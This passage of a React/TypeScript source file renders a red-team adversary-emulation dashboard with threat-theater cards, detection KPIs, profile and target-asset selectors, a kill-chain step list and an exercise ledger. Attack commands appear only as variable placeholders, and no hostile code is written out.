              type="button"
              onClick={handleResetSimulation}
              className="px-3 py-2 rounded-lg bg-slate-800 hover:bg-slate-700 border border-slate-700 text-slate-300 text-xs font-medium flex items-center gap-1.5 transition-colors cursor-pointer"
            >
              <RotateCcw className="w-3.5 h-3.5" />
              Reset
            </button>
          </div>
        </div>

        {/* 2026 Geopolitical Threat Theater & Escalation Readiness Matrix */}
        <LiveSyncedTriTeamBriefsPanel />

        {/* Interactive Red Team, Purple Team & Blue Team Adversarial Graphics Studio */}
        <div className="mt-5">
          <TriTeamAdversarialGraphicsStudio />
        </div>

        <div className="mt-5 pt-5 border-t border-slate-800 space-y-3">
          <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
            <div className="flex items-center gap-2 font-mono font-bold text-slate-100">
              <Globe className="w-4 h-4 text-red-400 shrink-0" />
              <span>Active Geopolitical Threat Theaters &amp; Sovereign Crisis Readiness</span>
            </div>
            <span className="font-mono text-[11px] text-slate-400">
              {GEOPOLITICAL_THEATERS.length} Priority Flashpoints · Click any theater to load &amp; run DORA/LPM kill-chain
            </span>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-5 gap-3">
            {GEOPOLITICAL_THEATERS.map((gt) => {
              const isSelected = selectedProfileId === gt.profileId;
              return (
                <div
                  key={gt.id}
                  className={`p-3.5 rounded-lg border flex flex-col justify-between space-y-2.5 transition-colors ${
                    isSelected
                      ? 'bg-red-950/30 border-red-500/70'
                      : 'bg-slate-950/75 border-slate-800 hover:border-slate-700'
                  }`}
                >
                  <div className="space-y-1.5">
                    <div className="flex items-center justify-between gap-1 text-[10px] font-mono">
                      <span
                        className={`font-bold ${
                          gt.escalationLevel === 'CRITICAL'
                            ? 'text-rose-400'
                            : gt.escalationLevel === 'HIGH'
                              ? 'text-amber-400'
                              : 'text-cyan-300'
                        }`}
                      >
                        {gt.escalationLevel} POSTURE
                      </span>
                      <span className="text-slate-500 truncate">{gt.actorSummary}</span>
                    </div>
                    <div className="text-xs font-bold text-slate-100 leading-snug">
                      {gt.theater}
                    </div>
                    <div className="text-[11px] text-slate-400 leading-relaxed">
                      {gt.briefingNote}
                    </div>
                  </div>

                  <div className="pt-2 border-t border-slate-800/80 space-y-2">
                    <div className="text-[10px] font-mono text-slate-500 truncate">
                      {gt.mandate}
                    </div>
                    <button
                      type="button"
                      disabled={isRunning}
                      onClick={() => handleLaunchGeopoliticalTheater(gt.profileId)}
                      className={`w-full py-1.5 px-2.5 rounded text-[11px] font-mono font-semibold flex items-center justify-center gap-1.5 transition-colors cursor-pointer disabled:opacity-50 ${
                        isSelected
                          ? 'bg-red-600 hover:bg-red-500 text-white'
                          : 'bg-slate-900 hover:bg-slate-800 border border-slate-700 text-slate-200 hover:text-cyan-300'
                      }`}
                    >
                      <Play className="w-3 h-3" />
                      <span>{isSelected && isRunning ? 'Running...' : 'Run Theater Test'}</span>
                    </button>
                  </div>
                </div>
              );
            })}
          </div>
        </div>

        {/* Auth & Persistence Status Bar */}
        {persistenceBanner && (
          <div
            className={`mt-4 px-4 py-2.5 rounded-lg border text-xs flex items-center justify-between gap-3 ${
              persistenceBanner.type === 'success'
                ? 'bg-emerald-950/50 border-emerald-800/70 text-emerald-200'
                : persistenceBanner.type === 'warning'
                ? 'bg-amber-950/50 border-amber-800/70 text-amber-200'
                : 'bg-slate-800/70 border-slate-700 text-slate-300'
            }`}
          >
            <span>{persistenceBanner.message}</span>
            {!user && (
              <button
                type="button"
                onClick={() => void signInWithGoogle()}
                className="px-2.5 py-1 rounded bg-cyan-500/20 hover:bg-cyan-500/30 border border-cyan-500/40 text-cyan-200 font-semibold whitespace-nowrap cursor-pointer"
              >
                Sign in to Persist
              </button>
            )}
          </div>
        )}
      </div>

      {/* KPI Summary Strip */}
      <div className="grid grid-cols-2 lg:grid-cols-4 gap-4">
        <div className="bg-slate-900 border border-slate-800 rounded-xl p-4">
          <div className="flex items-center justify-between text-xs text-slate-400">
            <span>Detection Coverage</span>
            <ShieldCheck className="w-4 h-4 text-emerald-400" />
          </div>
          <div className="mt-2 text-2xl font-bold font-mono tabular-nums text-slate-100">
            {runSummary.completedCount > 0 ? `${runSummary.detectionRatePct}%` : '—'}
          </div>
          <div className="mt-1 text-xs text-slate-400">
            {runSummary.completedCount > 0
              ? `${runSummary.blocked} blocked · ${runSummary.detected} alerted · ${runSummary.bypassed} bypassed`
              : 'Launch simulation to score controls'}
          </div>
        </div>

        <div className="bg-slate-900 border border-slate-800 rounded-xl p-4">
          <div className="flex items-center justify-between text-xs text-slate-400">
            <span>Mean Time to Detect (MTTD)</span>
            <Clock className="w-4 h-4 text-cyan-400" />
          </div>
          <div className="mt-2 text-2xl font-bold font-mono tabular-nums text-slate-100">
            {runSummary.avgMttd > 0 ? `${runSummary.avgMttd}s` : '—'}
          </div>
          <div className="mt-1 text-xs text-slate-400">DORA TLPT target &lt; 25s telemetry alert</div>
        </div>

        <div className="bg-slate-900 border border-slate-800 rounded-xl p-4">
          <div className="flex items-center justify-between text-xs text-slate-400">
            <span>Relational Target Assets</span>
            <Server className="w-4 h-4 text-sky-400" />
          </div>
          <div className="mt-2 text-2xl font-bold font-mono tabular-nums text-slate-100">
            {relationalAssets.length}
          </div>
          <div className="mt-1 text-xs text-slate-400">
            {relationalAssets.filter((a) => a.criticality === 'CRITICAL').length} critical in scope (GraphQL)
          </div>
        </div>

        <div className="bg-slate-900 border border-slate-800 rounded-xl p-4">
          <div className="flex items-center justify-between text-xs text-slate-400">
            <span>Recorded Exercises</span>
            <Activity className="w-4 h-4 text-amber-400" />
          </div>
          <div className="mt-2 text-2xl font-bold font-mono tabular-nums text-slate-100">
            {unifiedHistory.length}
          </div>
          <div className="mt-1 text-xs text-slate-400">
            {unifiedHistory.filter((u) => u.status === 'REMEDIATION_REQUIRED').length} with remediation items
          </div>
        </div>
      </div>

      {/* Dedicated Workspace Mode Switcher */}
      <div className="flex flex-wrap items-center justify-between gap-2 bg-slate-900 border border-slate-800 rounded-xl px-4 py-2.5 text-xs font-mono">
        <span className="text-slate-400">Red Team Command View:</span>
        <div className="flex flex-wrap items-center gap-1.5">
          {(
            [
              { id: 'combined', label: 'Unified Command (Dashboard + 3D Theater)' },
              { id: 'dashboard', label: 'Red Team Operations Dashboard Only' },
              { id: 'theater', label: '3D Globe & Scenario Builder Only' },
            ] as const
          ).map((mode) => (
            <button
              key={mode.id}
              type="button"
              onClick={() => setWorkspaceView(mode.id)}
              className={`px-3 py-1.5 rounded-lg border transition-colors cursor-pointer ${
                workspaceView === mode.id
                  ? 'bg-cyan-500/15 border-cyan-500/50 text-cyan-200 font-semibold'
                  : 'bg-slate-950 border-slate-800 text-slate-400 hover:text-slate-200'
              }`}
            >
              {mode.label}
            </button>
          ))}
        </div>
      </div>

      {/* Dedicated Red Team Operations Dashboard (Aggregated Campaigns + MITRE ATT&CK Success + Initiate/Halt Controls) */}
      {(workspaceView === 'combined' || workspaceView === 'dashboard') && (
        <RedTeamCampaignDashboard
          onFocusCampaignInTheater={(profId) => {
            if (ADVERSARY_PROFILES.some((p) => p.id === profId)) {
              setSelectedProfileId(profId);
            } else if (customScenarioProfile) {
              setSelectedProfileId('custom-builder-chain');
            }
            if (workspaceView === 'dashboard') {
              setWorkspaceView('combined');
            }
          }}
          onInjectSocScenario={onInjectScenario}
        />
      )}

      {/* 3D Global Adversary Emulation Kill-Chain Globe (D3.js + WebGL Animated Flow Lines) */}
      {(workspaceView === 'combined' || workspaceView === 'theater') && (
        <>
          <RedTeamAttackGlobe3D
            profileId={selectedProfile.id}
            profileCodeName={selectedProfile.codeName}
            actorGroup={selectedProfile.actorGroup}
            targetScope={selectedProfile.targetScope}
            steps={stepResults}
            activeStepIndex={activeStepIndex}
            isRunning={isRunning}
            onLaunchSimulation={handleLaunchSimulation}
          />

          {/* Red Team Scenario Builder (MITRE ATT&CK Chain Composer + Declarative JSON Suite) */}
          <RedTeamScenarioBuilder
            isSimulationRunning={isRunning}
            onExecuteCustomScenario={handleExecuteCustomScenario}
          />
        </>
      )}

      {/* Main Split: Profile Selector + Kill-Chain Execution Stream */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-6">
        {/* Left: Adversary Profile & Execution Mode */}
        <div className="xl:col-span-5 space-y-4">
          <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-4">
            <div className="flex items-center justify-between">
              <h2 className="text-sm font-semibold text-slate-100 flex items-center gap-2">
                <ShieldAlert className="w-4 h-4 text-red-400" />
                Adversary Emulation Profiles
              </h2>
              <span className="text-[11px] font-mono text-slate-400">
                {customScenarioProfile ? '4 Built-in + Custom' : '4 Profiles'}
              </span>
            </div>

            <div className="space-y-2.5">
              {customScenarioProfile && (
                <button
                  type="button"
                  disabled={isRunning}
                  onClick={() => setSelectedProfileId('custom-builder-chain')}
                  className={`w-full text-left p-3.5 rounded-lg border transition-colors cursor-pointer disabled:opacity-60 ${
                    selectedProfile.id === 'custom-builder-chain'
                      ? 'bg-cyan-950/40 border-cyan-500/60 text-slate-100'
                      : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 text-slate-300'
                  }`}
                >
                  <div className="flex items-center justify-between gap-2">
                    <span className="font-mono text-xs font-bold text-cyan-300">
                      {customScenarioProfile.codeName}
                    </span>
                    <span className="text-[11px] font-mono text-cyan-400">
                      {customScenarioProfile.steps.length} Chained TTPs
                    </span>
                  </div>
                  <div className="text-sm font-semibold text-slate-100 mt-1">
                    {customScenarioProfile.actorGroup}
                  </div>
                  <div className="text-xs text-slate-400 mt-0.5">
                    {customScenarioProfile.targetScope}
                  </div>
                </button>
              )}
              {ADVERSARY_PROFILES.map((profile) => {
                const isSelected = profile.id === selectedProfile.id;
                return (
                  <button
                    key={profile.id}
                    type="button"
                    disabled={isRunning}
                    onClick={() => setSelectedProfileId(profile.id)}
                    className={`w-full text-left p-3.5 rounded-lg border transition-colors cursor-pointer disabled:opacity-60 ${
                      isSelected
                        ? 'bg-red-950/35 border-red-500/60 text-slate-100'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 text-slate-300'
                    }`}
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span className="font-mono text-xs font-bold text-red-300">
                        {profile.codeName}
                      </span>
                      <span className="text-[11px] font-mono text-slate-400">
                        {profile.steps.length} TTPs
                      </span>
                    </div>
                    <div className="text-sm font-semibold text-slate-100 mt-1">
                      {profile.actorGroup}
                    </div>
                    <div className="text-xs text-slate-400 mt-0.5">{profile.originMotivation}</div>
                    <div className="text-[11px] font-mono text-cyan-400/90 mt-2">
                      {profile.doraTlptCategory}
                    </div>
                  </button>
                );
              })}
            </div>

            {/* Execution Mode Selector */}
            <div className="pt-3 border-t border-slate-800 space-y-2">
              <div className="text-xs font-semibold text-slate-300">Engagement Rules of Engagement</div>
              <div className="grid grid-cols-1 sm:grid-cols-3 gap-2">
                {(
                  [
                    { id: 'DORA_TLPT_AUDIT', label: 'DORA TLPT Audit' },
                    { id: 'PURPLE_TEAM_VALIDATE', label: 'Purple Validate' },
                    { id: 'BLIND_RED_TEAM', label: 'Blind Red Team' },
                  ] as const
                ).map((mode) => (
                  <button
                    key={mode.id}
                    type="button"
                    disabled={isRunning}
                    onClick={() => setExecutionMode(mode.id)}
                    className={`px-2.5 py-2 rounded-lg text-xs font-mono border transition-colors cursor-pointer ${
                      executionMode === mode.id
                        ? 'bg-cyan-500/15 border-cyan-500/50 text-cyan-200 font-semibold'
                        : 'bg-slate-950 border-slate-800 text-slate-400 hover:text-slate-200'
                    }`}
                  >
                    {mode.label}
                  </button>
                ))}
              </div>
            </div>
          </div>

          {/* Target Relational Assets Scope Card (GraphQL) */}
          <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-3">
            <div className="flex items-center justify-between gap-2">
              <h2 className="text-sm font-semibold text-slate-100 flex items-center gap-2">
                <Layers className="w-4 h-4 text-cyan-400" />
                In-Scope Relational Targets
              </h2>
              <button
                type="button"
                onClick={() => setShowAddAssetForm((v) => !v)}
                className="px-2.5 py-1 rounded-md bg-slate-800 hover:bg-slate-700 border border-slate-700 text-xs text-cyan-300 font-medium flex items-center gap-1 cursor-pointer"
              >
                <Plus className="w-3.5 h-3.5" />
                {showAddAssetForm ? 'Close' : 'Add Target'}
              </button>
            </div>

            {showAddAssetForm && (
              <form
                onSubmit={handleRegisterAsset}
                className="p-3.5 rounded-lg bg-slate-950 border border-slate-800 space-y-2.5 text-xs"
              >
                <div className="grid grid-cols-2 gap-2">
                  <input
                    value={assetCode}
                    onChange={(e) => setAssetCode(e.target.value)}
                    placeholder="Asset Code (AST-01)"
                    required
                    className="px-2.5 py-1.5 rounded bg-slate-900 border border-slate-700 text-slate-100 font-mono"
                  />
                  <input
                    value={ipAddress}
                    onChange={(e) => setIpAddress(e.target.value)}
                    placeholder="IP Address"
                    required
                    className="px-2.5 py-1.5 rounded bg-slate-900 border border-slate-700 text-slate-100 font-mono"
                  />
                </div>
                <input
                  value={hostname}
                  onChange={(e) => setHostname(e.target.value)}
                  placeholder="Hostname"
                  required
                  className="w-full px-2.5 py-1.5 rounded bg-slate-900 border border-slate-700 text-slate-100 font-mono"
                />
                <div className="grid grid-cols-2 gap-2">
                  <select
                    value={assetTier}
                    onChange={(e) => setAssetTier(e.target.value)}
                    className="px-2.5 py-1.5 rounded bg-slate-900 border border-slate-700 text-slate-100 font-mono"
                  >
                    <option value="PERIMETER_DMZ">PERIMETER_DMZ</option>
                    <option value="SDDC_MICROSEG">SDDC_MICROSEG</option>
                    <option value="APP_WORKLOAD">APP_WORKLOAD</option>
                    <option value="CORE_DATA_VAULT">CORE_DATA_VAULT</option>
                    <option value="OT_ICS_PURDUE_L2">OT_ICS_PURDUE_L2</option>
                  </select>
                  <select
                    value={criticality}
                    onChange={(e) =>
                      setCriticality(e.target.value as 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW')
                    }
                    className="px-2.5 py-1.5 rounded bg-slate-900 border border-slate-700 text-slate-100 font-mono"
                  >
                    <option value="CRITICAL">CRITICAL</option>
                    <option value="HIGH">HIGH</option>
                    <option value="MEDIUM">MEDIUM</option>
                    <option value="LOW">LOW</option>
                  </select>
                </div>
                <div className="grid grid-cols-2 gap-2">
                  <input
                    value={osPlatform}
                    onChange={(e) => setOsPlatform(e.target.value)}
                    placeholder="OS / Platform"
                    required
                    className="px-2.5 py-1.5 rounded bg-slate-900 border border-slate-700 text-slate-100"
                  />
                  <input
                    value={ownerTeam}
                    onChange={(e) => setOwnerTeam(e.target.value)}
                    placeholder="Owner Team"
                    required
                    className="px-2.5 py-1.5 rounded bg-slate-900 border border-slate-700 text-slate-100"
                  />
                </div>
                <button
                  type="submit"
                  disabled={isSavingAsset}
                  className="w-full py-1.5 rounded-md bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-semibold transition-colors cursor-pointer disabled:opacity-50"
                >
                  {isSavingAsset ? 'Persisting via GraphQL...' : 'Register Relational Asset'}
                </button>
              </form>
            )}

            <div className="divide-y divide-slate-800/80 max-h-56 overflow-y-auto">
              {relationalAssets.slice(0, 6).map((asset) => (
                <div
                  key={asset.assetCode}
                  className="py-2 flex items-center justify-between gap-2 text-xs"
                >
                  <div className="min-w-0">
                    <div className="font-mono text-slate-200 truncate">
                      {asset.hostname}
                    </div>
                    <div className="text-[11px] text-slate-400 font-mono">
                      {asset.ipAddress} · {asset.assetTier}
                    </div>
                  </div>
                  <div className="text-right shrink-0">
                    <span
                      className={`font-mono text-[11px] font-semibold ${
                        asset.criticality === 'CRITICAL'
                          ? 'text-red-400'
                          : asset.criticality === 'HIGH'
                          ? 'text-amber-400'
                          : 'text-cyan-400'
                      }`}
                    >
                      {asset.criticality}
                    </span>
                    <div className="text-[11px] text-slate-500">
                      {asset.edrCoverage ? 'EDR Protected' : 'No EDR'}
                    </div>
                  </div>
                </div>
              ))}
            </div>
          </div>
        </div>

        {/* Right: Interactive Kill-Chain Timeline + D3 ATT&CK Heatmap */}
        <div className="xl:col-span-7 space-y-6">
          {/* Live Kill-Chain Execution Table */}
          <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-4">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <div>
                <h2 className="text-sm font-semibold text-slate-100 flex items-center gap-2">
                  <Terminal className="w-4 h-4 text-amber-400" />
                  Kill-Chain Execution Telemetry — {selectedProfile.codeName}
                </h2>
                <p className="text-xs text-slate-400 mt-0.5">
                  Scope: {selectedProfile.targetScope}
                </p>
              </div>
              <button
                type="button"
                onClick={() => onNavigateTab('soar')}
                className="text-xs text-cyan-400 hover:text-cyan-300 flex items-center gap-1 font-medium cursor-pointer"
              >
                Open SOAR Remediation
                <ArrowRight className="w-3.5 h-3.5" />
              </button>
            </div>

            <div className="space-y-2.5">
              {stepResults.map((step, idx) => {
                const isActive = idx === activeStepIndex;
                return (
                  <div
                    key={step.id}
                    className={`p-3.5 rounded-lg border transition-colors ${
                      step.verdict === 'BYPASSED'
                        ? 'bg-red-950/30 border-red-700/60'
                        : step.verdict === 'BLOCKED'
                        ? 'bg-emerald-950/25 border-emerald-800/60'
                        : step.verdict === 'DETECTED'
                        ? 'bg-amber-950/25 border-amber-800/60'
                        : isActive
                        ? 'bg-cyan-950/30 border-cyan-500/60'
                        : 'bg-slate-950/60 border-slate-800'
                    }`}
                  >
                    <div className="flex flex-wrap items-center justify-between gap-2">
                      <div className="flex items-center gap-2 min-w-0">
                        <span className="font-mono text-xs text-slate-400 tabular-nums">
                          0{step.order}
                        </span>
                        <span className="font-mono text-xs font-bold text-cyan-300">
                          {step.techniqueId}
                        </span>
                        <span className="text-sm font-semibold text-slate-100 truncate">
                          {step.techniqueName}
                        </span>
                      </div>

                      <div className="flex items-center gap-2 text-xs font-mono shrink-0">
                        <span className="text-slate-400">{step.defenseLayer}</span>
                        {step.verdict === 'BLOCKED' && (
                          <span className="text-emerald-400 font-semibold flex items-center gap-1">
                            <CheckCircle2 className="w-3.5 h-3.5" />
                            BLOCKED ({step.observedMttdSec}s)
                          </span>
                        )}
                        {step.verdict === 'DETECTED' && (
                          <span className="text-amber-400 font-semibold flex items-center gap-1">
                            <AlertTriangle className="w-3.5 h-3.5" />
                            DETECTED ({step.observedMttdSec}s)
                          </span>
                        )}
                        {step.verdict === 'BYPASSED' && (
                          <span className="text-red-400 font-semibold flex items-center gap-1">
                            <XCircle className="w-3.5 h-3.5" />
                            BYPASSED ({step.observedMttdSec}s)
                          </span>
                        )}
                        {step.verdict === 'RUNNING' && (
                          <span className="text-cyan-400 font-semibold">EXECUTING...</span>
                        )}
                        {step.verdict === 'PENDING' && (
                          <span className="text-slate-500">STANDBY</span>
                        )}
                      </div>
                    </div>

                    <div className="mt-2 px-2.5 py-1.5 rounded bg-slate-950 border border-slate-800/80 font-mono text-[11px] text-slate-300 overflow-x-auto">
                      $ {step.commandPreview}
                    </div>

                    <div className="mt-2 flex flex-col sm:flex-row sm:items-center justify-between gap-1 text-xs">
                      <span className="text-slate-400">{step.telemetryNote}</span>
                      {(step.verdict === 'BYPASSED' || step.verdict === 'DETECTED') && (
                        <span className="text-cyan-300 font-medium">
                          Countermeasure: {step.blueTeamCountermeasure}
                        </span>
                      )}
                    </div>
                  </div>
                );
              })}
            </div>
          </div>

          {/* D3.js MITRE ATT&CK Detection vs Bypass Heatmap */}
          <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-3">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <div>
                <h2 className="text-sm font-semibold text-slate-100 flex items-center gap-2">
                  <Lock className="w-4 h-4 text-emerald-400" />
                  MITRE ATT&amp;CK Detection vs. Bypass Coverage Matrix (D3.js)
                </h2>
                <p className="text-xs text-slate-400 mt-0.5">
                  Hover or select any tactic-to-defense cell to inspect control resilience and remediation guidance.
                </p>
              </div>
              <button
                type="button"
                onClick={() => setHighContrastMatrix((v) => !v)}
                className="px-2.5 py-1 rounded-md bg-slate-800 hover:bg-slate-700 border border-slate-700 text-xs text-slate-300 flex items-center gap-1.5 cursor-pointer"
              >
                <Eye className="w-3.5 h-3.5" />
                {highContrastMatrix ? 'Standard Palette' : 'High-Contrast NOC'}
              </button>
            </div>

            <div ref={matrixContainerRef} className="w-full min-h-[268px]" />

            {/* Interactive Cell Readout */}
            <div className="p-3 rounded-lg bg-slate-950 border border-slate-800 text-xs flex flex-col sm:flex-row sm:items-center justify-between gap-2">
              {hoveredCell ? (
                <>
                  <div className="space-y-0.5">
                    <div className="font-mono text-slate-100 font-semibold">
                      {hoveredCell.layer} × {hoveredCell.tactic} — {hoveredCell.coveragePct}% Coverage
                    </div>
                    <div className="text-slate-400">
                      Sample TTP: <span className="text-cyan-300 font-mono">{hoveredCell.sampleTechnique}</span>
                    </div>
                  </div>
                  <div className="text-slate-300 sm:text-right max-w-md">{hoveredCell.gapNote}</div>
                </>
              ) : (
                <span className="text-slate-400">
                  Select a matrix cell above to inspect layer-specific ATT&amp;CK telemetry and bypass gaps.
                </span>
              )}
            </div>
          </div>
        </div>
      </div>

      {/* Real-Time Red Team Execution Log Mapped to MITRE ATT&CK Matrix */}
      <RedTeamExecutionLogPanel
        operationCode={selectedProfile.codeName}
        adversaryGroup={selectedProfile.actorGroup}
        isRunning={isRunning}
        mappedSteps={stepResults}
        entries={executionLogEntries}
        onLaunchSimulation={handleLaunchSimulation}
        onClearEntries={() => setExecutionLogEntries([])}
      />

      {/* Exercise Audit Ledger (Unified GraphQL/PostgreSQL + Firestore) */}
      <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-3">
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div>
            <h2 className="text-sm font-semibold text-slate-100">
              Red Team &amp; TLPT Exercise Ledger
            </h2>
            <p className="text-xs text-slate-400">
              Synchronized via GraphQL API and append-only audit records for DORA Art. 26 compliance verification.
            </p>
          </div>
          <button
            type="button"
            onClick={() => void refreshGraphqlState()}
            className="px-3 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 border border-slate-700 text-xs text-slate-200 font-mono cursor-pointer"
          >
            Refresh Ledger
          </button>
        </div>

        <div className="overflow-x-auto">
          <table className="w-full text-left text-xs">
            <thead>
              <tr className="border-b border-slate-800 text-slate-400 font-mono">
                <th className="py-2 pr-4">Operation Code</th>
                <th className="py-2 pr-4">Adversary Profile</th>
                <th className="py-2 pr-4">Mode</th>
                <th className="py-2 pr-4">Detection</th>
                <th className="py-2 pr-4">MTTD</th>
                <th className="py-2 pr-4">Blocked</th>
                <th className="py-2 pr-4">Status</th>
                <th className="py-2">Ledger Sync</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-800/70">
              {unifiedHistory.map((row) => (
                <tr key={row.code} className="hover:bg-slate-800/30">
                  <td className="py-2.5 pr-4 font-mono text-cyan-300 font-semibold">{row.code}</td>
                  <td className="py-2.5 pr-4 text-slate-200">{row.adversaryProfile}</td>
                  <td className="py-2.5 pr-4 font-mono text-slate-400">{row.executionMode}</td>
                  <td className="py-2.5 pr-4 font-mono tabular-nums text-slate-100 font-semibold">
                    {row.detectionRatePct}%
                  </td>
                  <td className="py-2.5 pr-4 font-mono tabular-nums text-slate-300">
                    {row.mttdSeconds}s
                  </td>
                  <td className="py-2.5 pr-4 font-mono tabular-nums text-slate-300">
                    {row.blockedSteps}/{row.totalSteps}
                  </td>
                  <td className="py-2.5 pr-4 font-mono">
                    <span
                      className={
                        row.status === 'COMPLETED'
                          ? 'text-emerald-400 font-semibold'
                          : 'text-amber-400 font-semibold'
                      }
                    >
                      {row.status}
                    </span>
                  </td>
                  <td className="py-2.5 font-mono text-slate-400">{row.sources.join(' + ')}</td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      {/* Complete MITRE ATT&CK (38 Tactics: Enterprise 14 + ICS 12 + Mobile 12) × NIST CSF 2.0 × SP 800-53 × ANSSI EBIOS-RM */}
      <MitreNistEbiosCoverageMatrix />
    </div>
  );
};

const LiveSyncedTriTeamBriefsPanel: React.FC = () => {
  const { briefs, updateBrief } = useTriTeamThreatSync();
  const [expandedBriefId, setExpandedBriefId] = useState<string | null>(null);

  if (briefs.length === 0) return null;

  return (
    <div
      data-testid="red-center-live-tri-team-briefs"
      className="mt-5 pt-5 border-t border-slate-800 space-y-3"
    >
      <div className="flex flex-wrap items-center justify-between gap-2 text-xs font-mono">
        <div className="flex items-center gap-2 font-bold text-slate-100">
          <Radio className="w-4 h-4 text-purple-400 shrink-0" />
          <span>Live Synced Threat Intelligence Queue — Red · Blue · Purple Teams</span>
        </div>
        <div className="flex flex-wrap items-center gap-3 text-[11px] text-slate-400 tabular-nums">
          <span className="text-rose-300">
            Red Emulated: {briefs.filter((b) => b.redBrief.status === 'EMULATED').length}/{briefs.length}
          </span>
          <span className="text-sky-300">
            Blue Contained: {briefs.filter((b) => b.blueBrief.status === 'CONTAINED').length}/{briefs.length}
          </span>
          <span className="text-emerald-300">
            Purple Closed: {briefs.filter((b) => b.purpleBrief.status === 'GAP_CLOSED').length}/{briefs.length}
          </span>
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-3">
        {briefs.slice(0, 6).map((brief) => {
          const isExpanded = expandedBriefId === brief.id;
          return (
            <div
              key={brief.id}
              role="button"
              tabIndex={0}
              aria-expanded={isExpanded}
              onClick={() => setExpandedBriefId(isExpanded ? null : brief.id)}
              onKeyDown={(e) => {
                if (e.key === 'Enter' || e.key === ' ') {
                  e.preventDefault();
                  setExpandedBriefId(isExpanded ? null : brief.id);
                }
              }}
              className={`p-3.5 rounded-xl bg-slate-950 border transition-colors cursor-pointer space-y-2 ${
                isExpanded
                  ? 'border-cyan-600/70'
                  : 'border-slate-800 hover:border-slate-700'
              }`}
            >
              <div className="flex items-center justify-between gap-2 text-[11px] font-mono">
                <div className="flex items-center gap-2 min-w-0">
                  <span
                    className={`font-bold ${
                      brief.severity === 'CRITICAL'
                        ? 'text-rose-400'
                        : brief.severity === 'HIGH'
                          ? 'text-amber-400'
                          : 'text-sky-400'
                    }`}
                  >
                    {brief.severity}
                  </span>
                  <span className="text-cyan-300 font-bold truncate">{brief.indicatorValue}</span>
                  <span className="text-slate-500">·</span>
                  <span className="text-slate-300 truncate">{brief.threatActor}</span>
                </div>
                <span className="text-[10px] text-cyan-400 shrink-0">
                  {isExpanded ? 'Hide Notes' : 'Forensic Notes'}
                </span>
              </div>

              <div className="flex flex-wrap items-center gap-3 text-[10px] font-mono">
                <span className="text-rose-300">RED: {brief.redBrief.status}</span>
                <span className="text-sky-300">BLUE: {brief.blueBrief.status}</span>
                <span className="text-purple-300">PURPLE: {brief.purpleBrief.status}</span>
                <span className="text-slate-500 ml-auto">{brief.mitreId}</span>
              </div>

              {isExpanded && (
                <div
                  onClick={(e) => e.stopPropagation()}
                  className="pt-2.5 mt-1 border-t border-slate-800 space-y-2 text-[11px]"
                >
                  <div className="font-mono text-[10px] text-cyan-300">
                    {brief.telemetryFingerprint} · {brief.feedSource} · {brief.asn} ({brief.countryCode})
                  </div>
                  {brief.frameworkCrosswalk && (
                    <div className="font-mono text-[10px] p-2 rounded bg-slate-900 border border-slate-800 space-y-0.5">
                      <div className="text-sky-300">
                        MITRE {brief.frameworkCrosswalk.mitreMatrix} ({brief.frameworkCrosswalk.mitreTacticId}) · NIST CSF {brief.frameworkCrosswalk.nistCsfFunction} ({brief.frameworkCrosswalk.nistCsfCategory})
                      </div>
                      <div className="text-amber-300">
                        NIST SP 800-53: {brief.frameworkCrosswalk.nist80053Controls.join(', ')} · {brief.frameworkCrosswalk.ebiosRmWorkshop}
                      </div>
                    </div>
                  )}
                  <p className="text-slate-300 leading-relaxed">{brief.forensicTelemetryNotes}</p>
                  <div className="p-2 rounded bg-slate-900 border border-slate-800 font-mono text-[10px] text-slate-300 break-all">
                    <span className="text-rose-400 font-bold">Red Cmd: </span>
                    {brief.redBrief.emulationCommand}
                  </div>
                  <div className="p-2 rounded bg-slate-900 border border-slate-800 font-mono text-[10px] text-slate-300 break-all">
                    <span className="text-sky-400 font-bold">Blue Containment: </span>
                    {brief.blueBrief.containmentCommand}
                  </div>
                  <div className="flex flex-wrap items-center gap-2 pt-1 font-mono text-[10px]">
                    <button
                      type="button"
                      onClick={() => {
                        const nowUtc = new Date().toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
                        updateBrief(brief.id, (curr) => ({
                          ...curr,
                          redBrief: { ...curr.redBrief, status: 'EMULATED', lastRunUtc: nowUtc },
                          blueBrief:
                            curr.blueBrief.status === 'MONITORING'
                              ? { ...curr.blueBrief, status: 'DETECTED', mttdSeconds: 1.7 }
                              : curr.blueBrief,
                        }));
                      }}
                      className="px-2 py-1 rounded bg-rose-950/70 hover:bg-rose-900/70 border border-rose-700 text-rose-200 font-semibold cursor-pointer"
                    >
                      Mark Red Emulated
                    </button>
                    <button
                      type="button"
                      onClick={() => {
                        updateBrief(brief.id, (curr) => ({
                          ...curr,
                          blueBrief: {
                            ...curr.blueBrief,
                            status: 'CONTAINED',
                            mttdSeconds: curr.blueBrief.mttdSeconds ?? 1.8,
                            mttcSeconds: 3.1,
                          },
                        }));
                      }}
                      className="px-2 py-1 rounded bg-sky-950/70 hover:bg-sky-900/70 border border-sky-700 text-sky-200 font-semibold cursor-pointer"
                    >
                      Mark Blue Contained
                    </button>
                    <button
                      type="button"
                      onClick={() => {
                        const nowUtc = new Date().toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
                        updateBrief(brief.id, (curr) => ({
                          ...curr,
                          redBrief: {
                            ...curr.redBrief,
                            status: 'EMULATED',
                            lastRunUtc: curr.redBrief.lastRunUtc ?? nowUtc,
                          },
                          blueBrief: {
                            ...curr.blueBrief,
                            status: 'CONTAINED',
